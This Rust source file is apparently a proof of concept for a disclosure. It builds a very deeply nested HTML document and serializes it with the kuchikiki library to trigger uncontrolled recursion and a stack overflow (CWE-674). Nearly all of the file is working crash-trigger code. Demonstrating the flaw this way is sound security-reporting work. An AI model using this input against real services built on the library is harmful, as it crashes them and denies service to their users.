// Local, offline PoC: demonstrates uncontrolled recursion (CWE-674) in
// kuchikiki's `Serialize for NodeRef` impl (src/serializer.rs) when
// serializing a deeply, linearly nested HTML document.
//
// This does not touch any live/remote system. It only builds a DOM tree
// in-process (via kuchikiki::parse_html, exactly as any consumer of this
// library would) from a *locally generated* string and then calls
// `.to_string()` (which calls `NodeRef::serialize`), to show the call
// stack grows O(nesting depth) and eventually overflows / aborts.
use kuchikiki::traits::*;

fn main() {
    let depth: usize = std::env::args()
        .nth(1)
        .and_then(|s| s.parse().ok())
        .unwrap_or(200_000);

    eprintln!("Building a linearly-nested HTML document of depth {depth} ...");
    let mut html = String::with_capacity(depth * 11);
    for _ in 0..depth {
        html.push_str("<div>");
    }
    html.push_str("leaf");
    for _ in 0..depth {
        html.push_str("</div>");
    }

    eprintln!("Parsing with kuchikiki::parse_html() (html5ever tree builder is iterative, this succeeds) ...");
    let document = kuchikiki::parse_html().one(html.as_str());
    eprintln!("Parsed OK. Now calling document.to_string() -> NodeRef::serialize(), which recurses per tree-depth level (src/serializer.rs) ...");

    // This call recurses into Serialize::serialize for each nested <div>,
    // once per nesting level, on the native call stack.
    let serialized = document.to_string();
    eprintln!("Serialization finished without crashing. Output length = {}", serialized.len());
}
